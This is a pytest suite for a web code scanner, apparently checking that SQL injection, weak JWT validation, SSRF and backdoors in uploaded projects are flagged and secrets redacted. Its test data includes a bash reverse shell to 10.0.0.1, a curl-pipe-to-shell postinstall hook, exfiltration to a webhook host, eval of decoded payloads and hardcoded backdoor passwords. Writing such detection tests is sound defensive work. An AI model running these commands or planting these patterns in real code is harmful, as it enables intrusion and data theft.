"""API, SQL injection and backdoor checks of uploaded code. All code and credentials here are made up."""
import io
import json
import pathlib
import zipfile

import pytest

import dispatch
import webscan

NEW = ("WEB-SQL-", "WEB-API-", "WEB-BD-")


def scan(files: dict) -> dict:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for path, text in files.items():
            z.writestr(path, text)
    doc = webscan.read_project_zip("shop.zip", buf.getvalue())["flows"][0]
    return {**dispatch.scan_any(doc["filename"], doc["content"]), "stored": json.dumps(doc["content"])}


def found(path: str, text: str) -> set:
    return {(f["ruleId"], f["severity"]) for f in scan({path: text, "index.html": "<p>shop</p>"})["findings"] if f["ruleId"].startswith(NEW)}


EXPRESS = "const express = require('express');\nconst app = express();\n"


@pytest.mark.parametrize("path,text,expected", [
    # SQL built from the request
    ("server.js", EXPRESS + 'db.query("SELECT * FROM users WHERE id = " + req.query.id);', ("WEB-SQL-001", "High")),
    ("server.js", EXPRESS + "db.query(`SELECT id, name FROM users WHERE name = '${req.body.name}'`);", ("WEB-SQL-001", "High")),
    ("server.js", EXPRESS + "const id = req.params.id;\ndb.query(`DELETE FROM orders WHERE id = ${id}`);", ("WEB-SQL-001", "High")),
    ("server.js", EXPRESS + "const { sort } = req.query;\nconst q = `SELECT * FROM items ORDER BY ${sort}`;", ("WEB-SQL-001", "High")),
    ("Repo.cs", 'var q = "SELECT * FROM Users WHERE Name = \'" + Request.Query["name"] + "\'";', ("WEB-SQL-001", "High")),
    ("Repo.cs", 'var u = db.Users.FromSqlRaw($"SELECT * FROM Users WHERE Id = {id}");', ("WEB-SQL-002", "Medium")),
    ("Repo.cs", 'var q = string.Format("SELECT * FROM Users WHERE Id = {0}", userId);', ("WEB-SQL-002", "Medium")),
    ("db.ts", "export const q = (t: string) => pool.query('UPDATE users SET name = ' + t);", ("WEB-SQL-002", "Medium")),
    ("db.ts", "sql.raw(`select * from users where id = ${id}`);", ("WEB-SQL-002", "Medium")),
    ("db.ts", "query += \" AND status = '\" + status + \"'\";", ("WEB-SQL-002", "Medium")),
    ("proc.sql", "SET @q = N'SELECT * FROM T WHERE Name = ''' + @name", ("WEB-SQL-002", "Medium")),
    ("server.js", EXPRESS + "const u = await User.findOne(req.body);", ("WEB-SQL-003", "Medium")),
    # API connections
    ("api.ts", "fetch(`https://api.shop.test/items?api_key=${key}`);", ("WEB-API-001", "Medium")),
    ("auth.js", "const jwt = require('jsonwebtoken');\nconst user = jwt.decode(token);", ("WEB-API-002", "High")),
    ("auth.js", "jwt.verify(token, key, { algorithms: ['none'] });", ("WEB-API-002", "High")),
    ("Program.cs", "o.TokenValidationParameters = new() { ValidateLifetime = false };", ("WEB-API-002", "High")),
    ("Program.cs", "o.TokenValidationParameters = new() { ValidateAudience = false };", ("WEB-API-002", "Medium")),
    ("server.js", EXPRESS + "app.delete('/orders/:id', remove);", ("WEB-API-003", "Medium")),
    ("OrdersController.cs", "public class OrdersController {\n [HttpPost]\n public IActionResult Add() => Ok();\n}", ("WEB-API-003", "Medium")),
    ("server.js", EXPRESS + "const r = await fetch(req.query.url);", ("WEB-API-004", "High")),
    ("Proxy.cs", 'var url = Request.Query["u"];\nvar r = await client.GetStringAsync(url);', ("WEB-API-004", "High")),
    ("Program.cs", "p.SetIsOriginAllowed(_ => true).AllowCredentials();", None),
    # possible backdoors
    ("login.js", 'if (password === "Zq8!letmein-maint") return admin;', ("WEB-BD-001", "High")),
    ("Login.cs", 'if (password.Equals("Zq8!letmein-maint")) return true;', ("WEB-BD-001", "High")),
    ("server.js", EXPRESS + "if (req.headers['x-debug-admin'] === 'yes') req.user = admin;", ("WEB-BD-001", "High")),
    ("config.js", "export const skipAuth = true;", ("WEB-BD-001", "Medium")),
    ("server.js", EXPRESS + "const { exec } = require('child_process');\nexec(req.query.cmd);", ("WEB-BD-002", "High")),
    ("server.js", EXPRESS + "eval(req.body.code);", ("WEB-BD-002", "High")),
    ("Run.cs", 'Process.Start(Request.Query["file"]);', ("WEB-BD-002", "High")),
    ("x.js", "eval(atob(payload));", ("WEB-BD-003", "High")),
    ("Load.cs", "var a = Assembly.Load(Convert.FromBase64String(blob));", ("WEB-BD-003", "High")),
    ("x.js", "const ok = true; // \nconst a = 'user‮';", ("WEB-BD-003", "High")),
    ("x.js", "exec('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1');", ("WEB-BD-004", "High")),
    ("x.js", "fetch('https://abc123.webhook.site/in', { method: 'POST', body: data });", ("WEB-BD-004", "Medium")),
    ("package.json", '{"scripts": {"postinstall": "curl https://files.test/x.sh | sh"}}', ("WEB-BD-004", "High")),
])
def test_risky_code_is_reported(path, text, expected):
    files = {path: text, "index.html": "<p>shop</p>"}
    got = {(f["ruleId"], f["severity"]) for f in scan(files)["findings"] if f["ruleId"].startswith(NEW)}
    if expected is None:          # reported under the older cross-origin rule
        assert ("WEB-CORS-001", "High") in {(f["ruleId"], f["severity"]) for f in scan(files)["findings"]}
    else:
        assert expected in got, got


@pytest.mark.parametrize("path,text", [
    # parameterised and fixed queries
    ("server.js", EXPRESS + "db.query('SELECT * FROM users WHERE id = $1', [req.query.id]);"),
    ("db.ts", "const rows = await sql`SELECT * FROM users WHERE id = ${id}`;"),
    ("db.ts", "const rows = await prisma.$queryRaw<User[]>`SELECT * FROM users WHERE id = ${id}`;"),
    ("Repo.cs", 'var u = db.Users.FromSqlInterpolated($"SELECT * FROM Users WHERE Id = {id}");'),
    ("Repo.cs", 'var n = db.Database.ExecuteSqlRaw("DELETE FROM Users WHERE Id = {0}", id);'),
    ("db.ts", "const TABLE = 'users';\nconst q = `SELECT * FROM ${TABLE}`;"),
    ("db.ts", 'const q = "SELECT id, name " + "FROM users";'),
    # ordinary words that look a little like queries
    ("ui.tsx", "const a = `Select ${n} items from the list`;\nconst b = 'Select a file from ' + folder;"),
    ("ui.tsx", "const t = `Delete from ${listName}?`;\nconst u = `Update ${name} settings`;"),
    ("ui.tsx", "const m = `Showing results where you left off: ${n}`;"),
    # ordinary password, token and request handling
    ("form.ts", 'if (typeof password === "string" && field.type === "password" && password !== "") send();'),
    ("lexer.ts", 'if (token === "else") next();'),
    ("form.tsx", 'const same = password === confirmPassword;\nconst k = <input autoComplete="current-password" />;'),
    ("client.ts", "const claims = jwtDecode(token);"),
    ("client.ts", "const m = /a+b/.exec(location.search);"),
    ("server.js", EXPRESS + "const id = parseInt(req.query.id, 10);\ndb.query('SELECT 1');\nconst m = pattern.exec(req.query.q);"),
    ("server.js", EXPRESS + "const r = await fetch(`https://api.shop.test/items/${req.params.id}`);"),
    ("server.js", EXPRESS + "app.post('/login', signIn);\napp.post('/payments/webhook', hook);"),
    ("server.js", EXPRESS + "app.delete('/orders/:id', requireAuth, remove);"),
    ("OrdersController.cs", "[Authorize]\npublic class OrdersController {\n [HttpPost]\n public IActionResult Add() => Ok();\n}"),
    ("Program.cs", 'app.MapPost("/orders", Add).RequireAuthorization();'),
    ("package.json", '{"scripts": {"postinstall": "patch-package", "build": "vite build"}}'),
    # commented-out code is not running code
    ("old.js", "// if (password === 'Zq8!letmein-maint') return admin;\n/* eval(atob(x)) */\nexport const a = 1;"),
])
def test_safe_code_is_not_reported(path, text):
    assert found(path, text) == set()


def test_dotnet_settings_are_redacted_and_reported():
    result = scan({
        "Shop/appsettings.json": '{"ConnectionStrings": {"Db": "Server=db;User Id=app;Password=Tr0ub4dor-made-up;TrustServerCertificate=True"}}',
        "Shop/web.config": '<appSettings><add key="PaymentApiKey" value="made-up-value-1234567" /></appSettings>',
        "Shop/Program.cs": 'var cs = "Data Source=db;Password=An0ther-made-up;";\nvar x = 1;',
    })
    for secret in ("Tr0ub4dor-made-up", "made-up-value-1234567", "An0ther-made-up"):
        assert secret not in result["stored"] and secret not in json.dumps({k: v for k, v in result.items() if k != "stored"})
    assert [f["ruleId"] for f in result["findings"]].count("WEB-SEC-001") == 3
    assert any(f["ruleId"] == "WEB-NET-002" for f in result["findings"])
    assert result["metadata"]["Framework seen"] == ".NET"


def test_other_languages_and_net_build_output():
    result = scan({"api/Program.cs": "var a = 1;", "api/bin/Debug/appsettings.json": "{}", "api/obj/x.cs": "eval", "tools/job.go": "package main",
                   "bin/start.js": "eval(atob(x));"})
    assert any(f["ruleId"] == "WEB-COV-001" and "job.go" in f["detail"] for f in result["findings"])
    assert "bin/start.js" in result["stored"] and "appsettings" not in result["stored"] and "obj/x.cs" not in result["stored"]
    assert any(f["ruleId"] == "WEB-BD-003" for f in result["findings"])


def test_test_files_are_only_checked_for_secrets():
    files = {"Shop.Tests/RepoTests.cs": 'var q = "SELECT * FROM U WHERE n = \'" + name;', "src/a.test.ts": "eval(atob(x));", "src/a.ts": "export const a = 1;"}
    assert not [f for f in scan(files)["findings"] if f["ruleId"].startswith(NEW)]


def test_every_new_finding_has_guidance():
    result = scan({"s.js": EXPRESS + 'db.query("SELECT * FROM users WHERE id = " + req.query.id);'})
    f = next(f for f in result["findings"] if f["ruleId"] == "WEB-SQL-001")
    assert f["fix"] and f["alternative"]["steps"] and f["example"]["after"]


def test_a_password_in_a_hidden_sign_in_is_not_stored():
    result = scan({"login.js": 'if (password === "Zq8!letmein-maint") return admin;'})
    assert "Zq8!letmein-maint" not in json.dumps(result)
    assert {"WEB-BD-001", "WEB-SEC-001"} <= {f["ruleId"] for f in result["findings"]}


def test_the_panda_test_dotnet_sample():
    path = pathlib.Path(__file__).resolve().parents[2] / "samples" / "Panda Test .NET.zip"
    doc = webscan.read_project_zip(path.name, path.read_bytes())["flows"][0]
    result = dispatch.scan_any(doc["filename"], doc["content"])
    for secret in ("PandaTest-not-a-real-password", "PandaTest-not-a-real-key", "PandaTest-hidden-login"):
        assert secret not in json.dumps([doc, result])
    assert {"WEB-SQL-001", "WEB-SQL-002", "WEB-API-001", "WEB-API-002", "WEB-API-003", "WEB-API-004", "WEB-BD-001", "WEB-BD-002",
            "WEB-BD-003", "WEB-BD-004", "WEB-CORS-001", "WEB-NET-002", "WEB-SEC-001", "WEB-JS-002",
            "WEB-DEP-002", "WEB-DEP-003", "WEB-CI-001", "WEB-CI-002", "WEB-CI-003", "WEB-CI-004", "WEB-CI-005"} <= {f["ruleId"] for f in result["findings"]}
    assert not [f for f in result["findings"] if "SafeOrdersController" in f["detail"]]
